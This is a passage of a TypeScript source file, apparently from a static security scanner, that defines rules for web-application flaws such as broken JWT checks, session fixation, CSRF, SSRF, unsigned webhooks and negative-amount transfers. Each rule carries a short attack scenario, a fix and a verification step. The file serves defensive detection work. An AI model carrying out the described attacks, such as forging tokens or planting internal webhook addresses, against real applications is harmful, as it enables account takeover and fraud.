import type { AstNode } from './astParser';
import { walkAst } from './astParser';
import type { RawDetection } from './layer1ConfigSecrets';
import { getRulePerspectives } from './threatMappingRegistry';

type RuleBody = Omit<RawDetection, 'ruleId' | 'engine' | 'file' | 'line' | 'column' | 'evidence' | 'perspectives' | 'sinkKey'>;

function rule(r: {
  family: string; title: string; description: string; category: string; cwe: string; owasp: string;
  severity: RawDetection['severity']; impact: string; attack: string; fix: string; example: string; verify: string;
}): RuleBody {
  return {
    vulnFamily: r.family,
    title: r.title,
    description: r.description,
    vulnerabilityCategory: r.category,
    cweId: r.cwe,
    owaspCategory: r.owasp,
    severity: r.severity,
    confidence: 'High',
    verificationStatus: 'Strong Evidence',
    verificationRationale: `Deterministic static match: ${r.description}`,
    userFriendlyExplanation: r.description,
    technicalExplanation: r.description,
    attackScenario: r.attack,
    potentialImpact: r.impact,
    recommendedRemediation: r.fix,
    remediationExample: { beforeLabel: 'Suggested fix', afterCode: r.example },
    verificationMethod: r.verify,
    references: [{ standard: 'CWE', id: r.cwe, label: r.title }],
    affectedComponents: [r.category],
  };
}

/** Pattern rules that cannot prove intent are reported for review. */
const HEURISTIC = { confidence: 'Medium' as const, verificationStatus: 'Needs Review' as const };

const RULES = {
  'BE-MISSING-AUTHZ': { ...rule({
    family: 'missing-authorization', title: 'Endpoint Reaches Protected Data Without an Authorization Check',
    description: 'No authentication middleware or identity check guards this handler before it reads or changes protected data.',
    category: 'Broken Access Control', cwe: 'CWE-862', owasp: 'A01:2021 Broken Access Control', severity: 'High',
    attack: 'An anonymous caller invokes the endpoint directly.',
    impact: 'Unauthorized reading or modification of records.',
    fix: 'Require authentication and check that the caller may act on the object.',
    example: 'router.delete(\'/:id\', requireAuth, requireOwner, handler);',
    verify: 'Call the endpoint without credentials and confirm it returns 401 or 403.',
  }), ...HEURISTIC },
  'BE-MASS-ASSIGNMENT': { ...rule({
    family: 'mass-assignment', title: 'Request Body Written Straight Into a Record',
    description: 'A client-controlled object or privileged field from the request body is stored without an allowlist.',
    category: 'Mass Assignment / Client-Controlled Trust Boundary', cwe: 'CWE-915', owasp: 'A01:2021 Broken Access Control', severity: 'High',
    attack: 'The caller adds "role": "admin" to the request body.',
    impact: 'Privilege escalation or corrupted records.',
    fix: 'Copy only the fields a user may set.',
    example: 'const user = new User({ name: req.body.name, email: req.body.email });',
    verify: 'Send an extra privileged field and confirm it is ignored.',
  }), ...HEURISTIC },
  'BE-SENSITIVE-LOG': { ...rule({
    family: 'sensitive-data-logging', title: 'Credential or Secret Written to Logs',
    description: 'A password, token, card number or whole request body is passed to a logger.',
    category: 'Sensitive Data in Logs', cwe: 'CWE-532', owasp: 'A09:2021 Security Logging and Monitoring Failures', severity: 'Medium',
    attack: 'Anyone with log access collects the credentials.',
    impact: 'Account takeover from log files or log services.',
    fix: 'Remove the value from the log call or redact it.',
    example: 'logger.info(\'login\', { user: req.body.username });',
    verify: 'Exercise the path and confirm the log holds no secret.',
  }), ...HEURISTIC },
  'BE-LOG-INJECTION': { ...rule({
    family: 'log-injection', title: 'Request Data Concatenated Into a Log Line',
    description: 'Unsanitized request text is joined into a log message, so line breaks forge entries.',
    category: 'Log Injection', cwe: 'CWE-117', owasp: 'A09:2021 Security Logging and Monitoring Failures', severity: 'Low',
    attack: 'A value containing a newline fakes a log entry.',
    impact: 'Misleading audit trails.',
    fix: 'Log request values as structured fields, or strip line breaks.',
    example: 'logger.info(\'search\', { term: req.query.q });',
    verify: 'Send a value with a newline and confirm it stays on one line.',
  }), ...HEURISTIC },
  'BE-ERROR-EXPOSURE': { ...rule({
    family: 'raw-error-exposure', title: 'Internal Error Returned to Client',
    description: 'A raw error object or stack trace is sent in the response.',
    category: 'Improper Error Handling & Information Exposure', cwe: 'CWE-209', owasp: 'A05:2021 Security Misconfiguration', severity: 'Low',
    attack: 'Malformed input reveals queries and file paths.',
    impact: 'Faster reconnaissance for further attacks.',
    fix: 'Log the error on the server and send a generic message.',
    example: 'res.status(500).json({ error: \'Internal error\' });',
    verify: 'Trigger a failure and confirm the body holds no internal detail.',
  }), ...HEURISTIC },
  'BE-ENV-EXPOSURE': rule({
    family: 'environment-exposure', title: 'Process Environment Sent in a Response',
    description: 'The whole of process.env is serialized to the client.',
    category: 'Sensitive Information Exposure', cwe: 'CWE-200', owasp: 'A05:2021 Security Misconfiguration', severity: 'High',
    attack: 'A caller reads every server secret.',
    impact: 'Full credential disclosure.',
    fix: 'Return only named, non-secret settings.',
    example: 'res.json({ version: process.env.APP_VERSION });',
    verify: 'Call the endpoint and confirm no secret is returned.',
  }),
  'BE-USER-RECORD-EXPOSURE': { ...rule({
    family: 'excessive-api-data', title: 'Full Account Record Returned to Client',
    description: 'An account document is returned without removing password or token fields.',
    category: 'Excessive Data Exposure', cwe: 'CWE-213', owasp: 'API3:2023 Broken Object Property Level Authorization', severity: 'Medium',
    attack: 'A caller reads password hashes from the JSON response.',
    impact: 'Disclosure of credential hashes and personal data.',
    fix: 'Select the fields to return.',
    example: 'res.json({ id: user.id, name: user.name });',
    verify: 'Inspect the response for sensitive fields.',
  }), ...HEURISTIC },
  'BE-JWT-FALLBACK-SECRET': rule({
    family: 'weak-jwt-verification', title: 'JWT Key Falls Back to a Hardcoded Value',
    description: 'The signing key uses a literal from the source code whenever the environment variable is unset.',
    category: 'Broken Authentication', cwe: 'CWE-798', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'High',
    attack: 'Anyone who reads the source signs their own token.',
    impact: 'Full authentication bypass wherever the variable is not configured.',
    fix: 'Fail at startup when the key is missing instead of supplying a default.',
    example: "const key = process.env.JWT_SECRET; if (!key) throw new Error('JWT_SECRET is required');",
    verify: 'Start without the variable and confirm the process refuses to run.',
  }),
  'BE-JWT-NO-EXPIRY': rule({
    family: 'token-without-expiry', title: 'JWT Signed Without an Expiry',
    description: 'jwt.sign() is called with no expiresIn option and no exp claim, so the token is valid for ever.',
    category: 'Session Management Misconfiguration', cwe: 'CWE-613', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'Medium',
    attack: 'A leaked token keeps working indefinitely.',
    impact: 'Permanent account access from one leak.',
    fix: 'Pass { expiresIn } and rotate with a refresh token.',
    example: 'jwt.sign(payload, key, { expiresIn: \'15m\' });',
    verify: 'Decode a token and confirm it has an exp claim.',
  }),
  'BE-JWT-TOKEN-TRUSTED': rule({
    family: 'weak-jwt-verification', title: 'JWT Verification Controlled by the Token Itself',
    description: 'The algorithm or verification key is taken from the unverified token header, or an unsigned token is accepted.',
    category: 'Broken Authentication', cwe: 'CWE-347', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'Critical',
    attack: 'A caller sends a token signed with their own key, or not signed at all.',
    impact: 'Impersonation of any user.',
    fix: 'Pin the algorithm and take keys only from server configuration.',
    example: 'jwt.verify(token, serverKey, { algorithms: [\'RS256\'] });',
    verify: 'Send a token signed with another key and confirm it is rejected.',
  }),
  'BE-PASSWORD-COMPARE': rule({
    family: 'cleartext-password-comparison', title: 'Stored Password Value Compared Directly With Request Input',
    description: 'The stored password field is compared with what the client sent, so the stored value is itself a working password.',
    category: 'Broken Authentication', cwe: 'CWE-287', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'High',
    attack: 'A caller who obtains the stored value signs in with it.',
    impact: 'Account takeover after any database leak.',
    fix: 'Verify with bcrypt, argon2 or scrypt.',
    example: 'await bcrypt.compare(req.body.password, user.passwordHash);',
    verify: 'Sign in with the stored value and confirm it is rejected.',
  }),
  'BE-CSRF-COOKIE-HANDLER': { ...rule({
    family: 'csrf-protection-missing', title: 'Cookie-Authenticated Write Without CSRF Protection',
    description: 'This request handler identifies the caller from a cookie and changes data without checking a CSRF token or the Origin header.',
    category: 'Cross-Site Request Forgery (CSRF)', cwe: 'CWE-352', owasp: 'A01:2021 Broken Access Control', severity: 'High',
    attack: 'Another site submits a form to this handler while the victim is signed in.',
    impact: 'Changes made in the victim\'s name.',
    fix: 'Check a CSRF token or the Origin header, and set SameSite on the cookie.',
    example: 'if (req.headers.origin !== APP_ORIGIN) return res.status(403).end();',
    verify: 'Replay the request from another origin and confirm it is rejected.',
  }), ...HEURISTIC },
  'BE-WEBSOCKET-ORIGIN': rule({
    family: 'websocket-origin', title: 'WebSocket Handshake Authenticated by Cookie Without an Origin Check',
    description: 'The upgrade request is authenticated from its cookie and its Origin header is never compared.',
    category: 'Cross-Site Request Forgery (CSRF)', cwe: 'CWE-1385', owasp: 'A01:2021 Broken Access Control', severity: 'High',
    attack: 'Another site opens a socket with the victim\'s cookie.',
    impact: 'Cross-site WebSocket hijacking.',
    fix: 'Reject upgrades whose Origin is not allowed.',
    example: 'if (request.headers.origin !== APP_ORIGIN) return socket.destroy();',
    verify: 'Connect with a foreign Origin and confirm the handshake fails.',
  }),
  'BE-PREDICTABLE-SESSION-ID': rule({
    family: 'predictable-session-id', title: 'Session Id Is a Counter',
    description: 'The session cookie holds a number that grows by one for every sign-in.',
    category: 'Broken Authentication', cwe: 'CWE-340', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'High',
    attack: 'An attacker signs in, then tries the numbers next to their own.',
    impact: 'Takeover of any active session.',
    fix: 'Use an unguessable id such as crypto.randomUUID().',
    example: 'const sid = crypto.randomUUID();',
    verify: 'Sign in twice and confirm the two ids are unrelated.',
  }),
  'BE-LOGOUT-SESSION-KEPT': { ...rule({
    family: 'logout-session-kept', title: 'Logout Leaves the Session Valid on the Server',
    description: 'Sessions are stored on the server, but logging out only clears the browser\'s cookie and nothing ever removes the stored session.',
    category: 'Session Management Misconfiguration', cwe: 'CWE-613', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'Medium',
    attack: 'A copied session id keeps working after the user signs out.',
    impact: 'Account access after logout.',
    fix: 'Delete the stored session when the user signs out.',
    example: "sessions.delete(req.cookies.sid);",
    verify: 'Sign out, replay the old cookie and confirm it is refused.',
  }), ...HEURISTIC },
  'BE-SESSION-FIXATION': rule({
    family: 'session-fixation', title: 'Session Kept Across Login',
    description: 'The login handler writes the identity into the session without regenerating the session id.',
    category: 'Broken Authentication', cwe: 'CWE-384', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'Medium',
    attack: 'An attacker plants a known session id before the victim signs in.',
    impact: 'Account takeover.',
    fix: 'Call req.session.regenerate() before storing the identity.',
    example: 'req.session.regenerate(() => { req.session.userId = user.id; });',
    verify: 'Confirm the session cookie changes at login.',
  }),
  'BE-CLEARTEXT-PASSWORD': rule({
    family: 'cleartext-password-storage', title: 'Password Stored Without Hashing',
    description: 'A request password is written to the database and the project contains no password hashing at all.',
    category: 'Cryptographic Weakness', cwe: 'CWE-256', owasp: 'A02:2021 Cryptographic Failures', severity: 'High',
    attack: 'A database leak hands over every password.',
    impact: 'Mass account compromise.',
    fix: 'Store a bcrypt, scrypt or argon2 hash.',
    example: 'const passwordHash = await bcrypt.hash(req.body.password, 12);',
    verify: 'Confirm the stored column holds a salted hash.',
  }),
  'BE-WEAK-PASSWORD-HASH': rule({
    family: 'weak-password-hash', title: 'Password Hashed With a Fast Digest',
    description: 'A password is hashed with a fast digest such as MD5, SHA-1 or a single unsalted SHA-2.',
    category: 'Cryptographic Weakness', cwe: 'CWE-916', owasp: 'A02:2021 Cryptographic Failures', severity: 'High',
    attack: 'After a leak the digests are cracked offline.',
    impact: 'Mass account compromise.',
    fix: 'Use bcrypt, scrypt or argon2 with a per-user salt.',
    example: 'const hash = await bcrypt.hash(password, 12);',
    verify: 'Confirm stored hashes are salted adaptive hashes.',
  }),
  'BE-PASSWORD-IN-QUERY': rule({
    family: 'password-in-query', title: 'Credential Accepted in the Query String',
    description: 'A password or secret is read from the URL.',
    category: 'Sensitive Information Exposure', cwe: 'CWE-598', owasp: 'A04:2021 Insecure Design', severity: 'Medium',
    attack: 'The password is read from server logs, proxy logs or browser history.',
    impact: 'Credential disclosure.',
    fix: 'Accept credentials only in a POST body.',
    example: "app.post('/login', (req, res) => check(req.body.password));",
    verify: 'Confirm no GET route reads a password.',
  }),
  'BE-JWT-HAND-DECODED': rule({
    family: 'weak-jwt-verification', title: 'JWT Claims Read Without Verifying the Signature',
    description: 'The token payload is base64-decoded and trusted without any signature check.',
    category: 'Broken Authentication', cwe: 'CWE-347', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'Critical',
    attack: 'A caller writes any claims into a token and sends it.',
    impact: 'Impersonation of any user.',
    fix: 'Read claims only from the value returned by jwt.verify().',
    example: "const claims = jwt.verify(token, key, { algorithms: ['HS256'] });",
    verify: 'Send a token with an altered payload and confirm it is rejected.',
  }),
  'BE-JWT-WEAK-OPTIONS': rule({
    family: 'weak-jwt-verification', title: 'JWT Verification Weakened by Its Options',
    description: 'jwt.verify() ignores expiry or permits the "none" algorithm.',
    category: 'Broken Authentication', cwe: 'CWE-347', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'High',
    attack: 'A stolen or forged token is accepted.',
    impact: 'Authentication bypass.',
    fix: 'Pin the algorithm and keep expiry checks on.',
    example: 'jwt.verify(token, key, { algorithms: [\'HS256\'] });',
    verify: 'Send an expired and an unsigned token and confirm both are rejected.',
  }),
  'BE-USER-ENUMERATION': { ...rule({
    family: 'user-enumeration', title: 'Login Failures Reveal Which Accounts Exist',
    description: 'Unknown accounts and wrong passwords are answered with different messages.',
    category: 'Sensitive Information Exposure', cwe: 'CWE-204', owasp: 'A05:2021 Security Misconfiguration', severity: 'Low',
    attack: 'A caller tries names until the message changes.',
    impact: 'A list of valid accounts to attack.',
    fix: 'Answer both failures with the same message.',
    example: 'res.status(401).send(\'Invalid username or password\');',
    verify: 'Confirm both failures return identical responses.',
  }), ...HEURISTIC },
  'BE-DEBUG-INTERFACE': { ...rule({
    family: 'debug-interface', title: 'Developer Console or Debug Mode Enabled',
    description: 'A debug console or development mode is switched on in server code.',
    category: 'Security Misconfiguration', cwe: 'CWE-489', owasp: 'A05:2021 Security Misconfiguration', severity: 'Medium',
    attack: 'A visitor explores the schema and reads verbose errors.',
    impact: 'Internal structure and errors are disclosed.',
    fix: 'Enable it only outside production.',
    example: 'graphqlHTTP({ schema, graphiql: process.env.NODE_ENV !== \'production\' });',
    verify: 'Confirm the console is unreachable in production.',
  }), ...HEURISTIC },
  'BE-STATIC-ROOT': { ...rule({
    family: 'static-root-exposure', title: 'Project Root Served as Static Files',
    description: 'The whole project directory is served to anyone who asks.',
    category: 'Sensitive Information Exposure', cwe: 'CWE-538', owasp: 'A05:2021 Security Misconfiguration', severity: 'High',
    attack: 'A caller downloads source and configuration files.',
    impact: 'Source code and secrets are disclosed.',
    fix: 'Serve only a dedicated public directory.',
    example: 'app.use(express.static(path.join(__dirname, \'public\')));',
    verify: 'Request package.json and confirm it is not served.',
  }), ...HEURISTIC },
  'BE-CARD-DATA-STORAGE': { ...rule({
    family: 'card-data-storage', title: 'Card Security Code Stored',
    description: 'A CVV or CVC field is written to the database.',
    category: 'Cleartext Storage of Sensitive Data', cwe: 'CWE-312', owasp: 'A05:2021 Security Misconfiguration', severity: 'High',
    attack: 'A database leak hands over usable card data.',
    impact: 'Card fraud and a PCI DSS violation.',
    fix: 'Never keep the security code; store a provider token and the last four digits.',
    example: 'await db.payments.insert({ last4, providerToken });',
    verify: 'Confirm no stored column holds a security code.',
  }), ...HEURISTIC },
  'BE-COOKIE-IDENTITY': { ...rule({
    family: 'cookie-identity', title: 'Login Remembered as a Plain Value in a Cookie',
    description: 'The cookie set at sign-in holds the user name or id itself, unsigned, and the server believes whatever comes back.',
    category: 'Broken Authentication', cwe: 'CWE-565', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'High',
    attack: 'A visitor writes somebody else\'s name into the cookie and is that person.',
    impact: 'Any account can be taken over without a password.',
    fix: 'Store a random session id or a signed token in the cookie and look the user up on the server.',
    example: 'req.session.userId = user.id;',
    verify: 'Change the cookie to another user\'s name and confirm the server refuses it.',
  }), ...HEURISTIC },
  'BE-SOCKET-NO-AUTH': { ...rule({
    family: 'socket-no-auth', title: 'Socket Connections Are Never Asked Who They Are',
    description: 'The application has accounts with passwords, but its sockets accept messages from anybody and pass them on or store them.',
    category: 'Broken Authentication', cwe: 'CWE-306', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'High',
    attack: 'A stranger opens a socket and sends messages under another user\'s name.',
    impact: 'Forged messages, and private ones read by strangers.',
    fix: 'Check the session or token when the socket connects and take the sender from it.',
    example: 'io.use((socket, next) => verify(socket.handshake.auth.token, next));',
    verify: 'Connect without signing in and confirm the server closes the connection.',
  }), ...HEURISTIC },
  'BE-PASSWORD-CHANGE-UNCONFIRMED': { ...rule({
    family: 'password-change-unconfirmed', title: 'Password Changed Without Asking for the Current One',
    description: 'A signed-in user\'s password is replaced and neither the old password nor a second factor is checked.',
    category: 'Broken Authentication', cwe: 'CWE-620', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'Medium',
    attack: 'Whoever gets hold of an open session sets a new password and locks the owner out.',
    impact: 'A short session theft becomes a permanent account takeover.',
    fix: 'Ask for the current password and compare it before storing the new one.',
    example: 'if (!await bcrypt.compare(currentPassword, user.password)) return res.sendStatus(403);',
    verify: 'Send the request without the current password and confirm it is refused.',
  }), ...HEURISTIC },
  'BE-TOKEN-FOR-ANYONE': { ...rule({
    family: 'token-for-anyone', title: 'Sign-In Issues a Token Without Asking for Proof',
    description: 'The endpoint signs a token or opens a session for the user named in the request and checks no password, code or key.',
    category: 'Broken Authentication', cwe: 'CWE-306', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'Critical',
    attack: 'A visitor asks for the token of any user by name.',
    impact: 'Every account is open.',
    fix: 'Verify a password, a one-time code or another credential before issuing the token.',
    example: 'if (!await bcrypt.compare(password, user.hash)) return res.sendStatus(401);',
    verify: 'Request a token with nothing but a user name and confirm it is refused.',
  }), ...HEURISTIC },
  'BE-CLIENT-ADMIN-FLAG': { ...rule({
    family: 'client-admin-flag', title: 'Administrator Decided by a Value the Client Sends',
    description: 'A query value, header or cookie says whether the caller is an administrator.',
    category: 'Broken Access Control', cwe: 'CWE-639', owasp: 'A01:2021 Broken Access Control', severity: 'High',
    attack: 'Anyone adds the flag to a request and is treated as an administrator.',
    impact: 'Full administrative access.',
    fix: 'Take the role from the verified session or the database.',
    example: 'if (req.user.role === "admin") next();',
    verify: 'Send the flag as an ordinary user and confirm it changes nothing.',
  }), ...HEURISTIC },
  'BE-RESET-CODE-RETURNED': { ...rule({
    family: 'reset-code-returned', title: 'Reset Code Sent Back to Whoever Asked for It',
    description: 'The handler creates a one-time code or reset token and puts it in its own reply.',
    category: 'Broken Authentication', cwe: 'CWE-640', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'High',
    attack: 'Ask for a reset of somebody else\'s account and read the code from the reply.',
    impact: 'Takeover of any account.',
    fix: 'Send the code only to the address on file and answer the same for every account.',
    example: 'await mail(user.email, token); res.json({ ok: true });',
    verify: 'Request a reset and confirm the reply holds no code.',
  }), ...HEURISTIC },
  'BE-UNAWAITED-CHECK': rule({
    family: 'unawaited-security-check', title: 'Security Check Whose Answer Is Never Awaited',
    description: 'An async check is used as a condition without await. A promise is always true, so the check never refuses anyone.',
    category: 'Broken Authentication', cwe: 'CWE-287', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'High',
    attack: 'Send a wrong password or no permission at all; the request goes through.',
    impact: 'The protection the check stands for does not exist.',
    fix: 'Await the call before testing its result.',
    example: 'if (!(await verifyPassword(user, input))) throw new ForbiddenError();',
    verify: 'Send a wrong value and confirm the request is refused.',
  }),
  'BE-OPEN-PROFILE-PAGE': { ...rule({
    family: 'idor-bola', title: 'Page Shows Private Fields of Whoever the Address Names',
    description: 'The page looks a person up by the id in its address and shows private fields without asking who is looking.',
    category: 'Broken Access Control', cwe: 'CWE-639', owasp: 'A01:2021 Broken Access Control', severity: 'High',
    attack: 'Change the number in the address.',
    impact: 'Private data of every user can be read one by one.',
    fix: 'Read the session first and only show the record that belongs to it.',
    example: 'const session = await auth(); if (session?.user.id !== params.id) notFound();',
    verify: 'Open another person\'s address while signed out and confirm it is refused.',
  }), ...HEURISTIC },
  'BE-SLOW-VALIDATOR': rule({
    family: 'redos', title: 'Validation Pattern That Backtracks Exponentially',
    description: 'A repetition inside a repetition lets one short text be split in millions of ways, and the validator tries them all.',
    category: 'Denial of Service', cwe: 'CWE-1333', owasp: 'A05:2021 Security Misconfiguration', severity: 'Medium',
    attack: 'Send a long run of letters that fails at the very end.',
    impact: 'One request keeps the server busy for minutes.',
    fix: 'Use the built-in check, such as isEmail(), or limit the length before the pattern runs.',
    example: "body('email').isLength({ max: 254 }).isEmail()",
    verify: 'Send 40 letters followed by a space and confirm the reply is immediate.',
  }),
  'BE-HEADER-PRESENCE-AUTH': { ...rule({
    family: 'header-presence-auth', title: 'Access Granted to Any Request That Merely Has a Login Header',
    description: 'The guard asks whether the login header is there and never looks at what it says.',
    category: 'Broken Authentication', cwe: 'CWE-287', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'Critical',
    attack: 'Send the header with any text in it.',
    impact: 'Every protected address is open to everyone.',
    fix: 'Verify the token in the header before calling next().',
    example: 'req.user = jwt.verify(header.slice(7), key); next();',
    verify: 'Send the header with a made-up value and confirm the request is refused.',
  }), ...HEURISTIC },
  'BE-UNSIGNED-TOKEN': { ...rule({
    family: 'unsigned-token', title: 'Login Token That Is Only Encoded, Not Signed',
    description: 'The token is base64 text naming the user, and the server believes whatever it decodes.',
    category: 'Broken Authentication', cwe: 'CWE-345', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'Critical',
    attack: 'Encode another user\'s id or an administrator role and send it as the token.',
    impact: 'Anyone can sign in as anyone.',
    fix: 'Use a signed token or a random session id kept on the server.',
    example: 'const token = jwt.sign({ sub: user.id }, key, { expiresIn: \'15m\' });',
    verify: 'Change one field of a token and confirm it is refused.',
  }), ...HEURISTIC },
  'BE-WEBHOOK-UNSIGNED': { ...rule({
    family: 'unsigned-webhook', title: 'Payment Event Accepted Without a Signature Check',
    description: 'The handler acts on the type of a payment event without proving that the payment provider sent it.',
    category: 'Broken Authentication', cwe: 'CWE-345', owasp: 'A08:2021 Software and Data Integrity Failures', severity: 'High',
    attack: 'Post a made-up "payment completed" event to the address.',
    impact: 'Goods or credit without payment.',
    fix: 'Verify the provider\'s signature over the raw body first.',
    example: 'const event = stripe.webhooks.constructEvent(rawBody, signature, endpointSecret);',
    verify: 'Post an unsigned event and confirm it is refused.',
  }), ...HEURISTIC },
  'BE-RESET-TOKEN-NEVER-EXPIRES': { ...rule({
    family: 'reset-token-expiry', title: 'Password Reset Accepts a Token Without Looking at Its Age',
    description: 'The reset looks the token up and changes the password, but nothing compares an expiry time.',
    category: 'Broken Authentication', cwe: 'CWE-640', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'Medium',
    attack: 'Use a reset link found in an old mailbox or log.',
    impact: 'Account takeover with an old link.',
    fix: 'Store an expiry time and refuse the token after it.',
    example: 'where: { token, expiresAt: { gt: new Date() } }',
    verify: 'Use a link after its lifetime and confirm it is refused.',
  }), ...HEURISTIC },
  'BE-RESET-KEEPS-SESSIONS': { ...rule({
    family: 'reset-keeps-sessions', title: 'Sessions Stay Valid After a Password Reset',
    description: 'The reset stores a new password but leaves the stored sessions or refresh tokens of the account in place.',
    category: 'Session Management Misconfiguration', cwe: 'CWE-613', owasp: 'A07:2021 Identification and Authentication Failures', severity: 'Medium',
    attack: 'Keep using a stolen session after the owner has reset the password.',
    impact: 'A reset does not lock the attacker out.',
    fix: 'Delete all sessions and refresh tokens of the user in the same step.',
    example: 'await db.session.deleteMany({ where: { userId: user.id } });',
    verify: 'Reset the password and confirm older sessions are refused.',
  }), ...HEURISTIC },
  'BE-TOKEN-CLEARTEXT': { ...rule({
    family: 'cleartext-token-storage', title: 'Key or Reset Token Kept Readable in the Database',
    description: 'A secret that opens an account is stored and looked up as it is, not as a digest.',
    category: 'Cryptographic Weakness', cwe: 'CWE-312', owasp: 'A02:2021 Cryptographic Failures', severity: 'Low',
    attack: 'Read the table through a leak or a backup and use the values directly.',
    impact: 'Every stored key or open reset link can be used.',
    fix: 'Store a SHA-256 digest of the random value and look that up.',
    example: 'where: { tokenHash: sha256(token) }',
    verify: 'Confirm the stored column differs from the value handed out.',
  }), ...HEURISTIC },
  'BE-CREDENTIAL-IN-COOKIE': { ...rule({
    family: 'credential-in-cookie', title: 'Password or PIN Itself Stored in a Cookie',
    description: 'The cookie that marks a visitor as signed in holds the secret they typed.',
    category: 'Session Management Misconfiguration', cwe: 'CWE-315', owasp: 'A02:2021 Cryptographic Failures', severity: 'Medium',
    attack: 'Read the cookie from a shared computer or a log and learn the password.',
    impact: 'Disclosure of a password that cannot be withdrawn by signing out.',
    fix: 'Set a random session id and keep the state on the server.',
    example: 'res.cookie(\'sid\', randomUUID(), { httpOnly: true, secure: true });',
    verify: 'Sign in and confirm no cookie holds the password.',
  }), ...HEURISTIC },
  'BE-GRAPHQL-SECRET-FIELD': { ...rule({
    family: 'graphql-secret-field', title: 'GraphQL Type Offers a Password or Identity Number',
    description: 'An output type of the schema has a password, card or social security field, which any query can ask for.',
    category: 'Excessive Data Exposure', cwe: 'CWE-213', owasp: 'API3:2023 Broken Object Property Level Authorization', severity: 'High',
    attack: 'Add the field to a query that returns a user.',
    impact: 'Disclosure of password hashes or identity numbers.',
    fix: 'Remove the field from the output type.',
    example: 'type User { id: ID! name: String }',
    verify: 'Query the field and confirm the schema refuses it.',
  }), ...HEURISTIC },
  'BE-TEMPLATE-UNESCAPED': { ...rule({
    family: 'template-unescaped', title: 'HTML Template Filled Without Escaping the Values',
    description: 'Placeholders of an HTML text are replaced with the given values as they are, so markup in a value becomes part of the page or mail.',
    category: 'Cross-Site Scripting (XSS)', cwe: 'CWE-79', owasp: 'A03:2021 Injection', severity: 'Medium',
    attack: 'Put a link or a form into a name that a mail or page shows.',
    impact: 'Forged content in the name of the application.',
    fix: 'Escape every value before it is put in.',
    example: 'html.replace(`{{${key}}}`, () => escapeHtml(value))',
    verify: 'Use a name with markup and confirm it is shown as text.',
  }), ...HEURISTIC },
  'BE-WEBSOCKET-ANY-ORIGIN': { ...rule({
    family: 'websocket-origin', title: 'WebSocket Server Accepts Every Origin',
    description: 'The check made for new connections always says yes.',
    category: 'Cross-Site Request Forgery (CSRF)', cwe: 'CWE-1385', owasp: 'A01:2021 Broken Access Control', severity: 'Medium',
    attack: 'A page the user visits opens a socket to the server from their browser.',
    impact: 'Other sites use the server on behalf of its users.',
    fix: 'Compare the Origin header with the addresses of the application.',
    example: 'verifyClient: ({ origin }) => ALLOWED.has(origin)',
    verify: 'Connect with a foreign Origin and confirm the handshake fails.',
  }), ...HEURISTIC },
  'BE-UPLOAD-CLIENT-NAME': { ...rule({
    family: 'unrestricted-file-upload', title: 'Upload Saved Under the Name and Type the Client Chose',
    description: 'The uploaded file is written with the file name of the request, and nothing looks at its type.',
    category: 'Unrestricted File Upload', cwe: 'CWE-434', owasp: 'A04:2021 Insecure Design', severity: 'High',
    attack: 'Upload a page or script, or a name that already exists.',
    impact: 'Overwritten files and active content on the own site.',
    fix: 'Generate the name on the server and accept only listed types.',
    example: 'const name = `${randomUUID()}.png`;',
    verify: 'Upload an .html file and confirm it is refused.',
  }), ...HEURISTIC },
  'FE-QUERY-REDIRECT': { ...rule({
    family: 'open-redirect', title: 'Page Address From the Query Followed Without a Check',
    description: 'A value of the query string is handed to the router as the next address.',
    category: 'Open Redirect', cwe: 'CWE-601', owasp: 'A01:2021 Broken Access Control', severity: 'Medium',
    attack: 'Send a sign-in link that ends on a copy of the site.',
    impact: 'Phishing that starts on the real site.',
    fix: 'Follow only addresses that start with a single slash.',
    example: 'if (/^\\/(?![/\\\\])/.test(next)) router.replace(next);',
    verify: 'Pass a foreign address and confirm it is not followed.',
  }), ...HEURISTIC },
  'BE-STORED-WEBHOOK-SSRF': { ...rule({
    family: 'ssrf', title: 'Server Calls Any Webhook Address a User Saved',
    description: 'The address is taken from the request, stored, and later requested by the server without looking where it leads.',
    category: 'Server-Side Request Forgery (SSRF)', cwe: 'CWE-918', owasp: 'A10:2021 Server-Side Request Forgery', severity: 'Medium',
    attack: 'Save an address inside the server\'s own network.',
    impact: 'Requests to internal services.',
    fix: 'Resolve the host and refuse private and loopback addresses.',
    example: 'if (isPrivateAddress(await resolve(url.hostname))) throw new Error("not allowed");',
    verify: 'Save http://127.0.0.1 and confirm no request is made.',
  }), ...HEURISTIC },
  'BE-NEGATIVE-AMOUNT': { ...rule({
    family: 'negative-amount', title: 'Balance Changed by an Amount That May Be Negative',
    description: 'An amount from the request is subtracted from a balance and nothing refuses a value below zero.',
    category: 'Business Logic', cwe: 'CWE-840', owasp: 'A04:2021 Insecure Design', severity: 'High',
    attack: 'Send a negative amount: the sender gains what the receiver loses.',
    impact: 'Theft or creation of funds.',
    fix: 'Refuse amounts that are not greater than zero before using them.',
    example: 'if (!(amount > 0)) return res.sendStatus(400);',
    verify: 'Send -1 and confirm it is refused.',
  }), ...HEURISTIC },
  'BE-WEBHOOK-REPLAY': { ...rule({
    family: 'webhook-replay', title: 'Payment Event Credited Again Each Time It Arrives',
    description: 'A payment event adds to a balance and nothing remembers that the event was already handled.',
    category: 'Business Logic', cwe: 'CWE-840', owasp: 'A04:2021 Insecure Design', severity: 'Medium',
    attack: 'The provider repeats an unanswered event, or somebody replays a captured one: the account is credited every time.',
    impact: 'Credit without payment.',
    fix: 'Store the event id under a unique constraint in the same transaction and stop when it is already there.',
    example: 'await tx.insert(processedEvents).values({ id: event.id }); // unique: a repeat fails',
    verify: 'Deliver the same event twice and confirm the balance changes once.',
  }), ...HEURISTIC },
  'SQL-RLS-MISSING': { ...rule({
    family: 'row-security', title: 'Table With Personal Rows Has No Row Level Security',
